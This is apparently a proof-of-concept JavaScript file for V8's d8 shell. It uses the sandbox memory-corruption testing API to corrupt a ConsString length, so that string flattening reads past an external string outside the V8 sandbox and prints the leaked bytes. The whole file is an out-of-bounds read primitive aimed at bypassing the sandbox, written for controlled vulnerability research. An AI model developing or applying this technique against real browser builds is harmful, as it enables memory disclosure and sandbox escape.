// Controlled experiment for the StringSlowFlatten leaf copy.
//
// The d8 used here is built with the sandbox memory-corruption API, but with
// ExternalStringsCage disabled for external string payloads, so read() keeps
// its characters on the normal heap - exactly like a production build.
//
// Corrupting a ConsString length therefore makes String::WriteToFlat read past
// a heap-backed external string. That access leaves the sandbox and lands in
// ordinary heap memory, which the crash filter does not treat as a safe
// region.
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires sandbox memory-corruption API');
}

const A = read('pocs/nocage-a-772846151.txt');
const B = read('pocs/nocage-b-772846151.txt');
print('A.len=' + A.length + ' A.addr=' + Sandbox.getAddressOf(A));
print('B.len=' + B.length + ' B.addr=' + Sandbox.getAddressOf(B));
%DebugPrint(A);

const root = '\u0800' + A;   // two-byte ConsString: keeps isWellFormed on the
                             // slow path so Flatten() -> StringSlowFlatten runs.
const EXACT = 4096;
const OVER = 64;
Sandbox.corruptObjectField(root, 'length', 1 + EXACT + OVER);
print('CORRUPTED root.length=' + (1 + EXACT + OVER));

const r = String.prototype.isWellFormed.call(root);
print('RETURNED ' + r + ' root.length=' + root.length);

let txt = '';
for (let i = EXACT; i < EXACT + 12; i++) {
  txt += String.fromCharCode(root.charCodeAt(i) & 0xff);
}
print('LEAK_HEAD=' + JSON.stringify(txt));
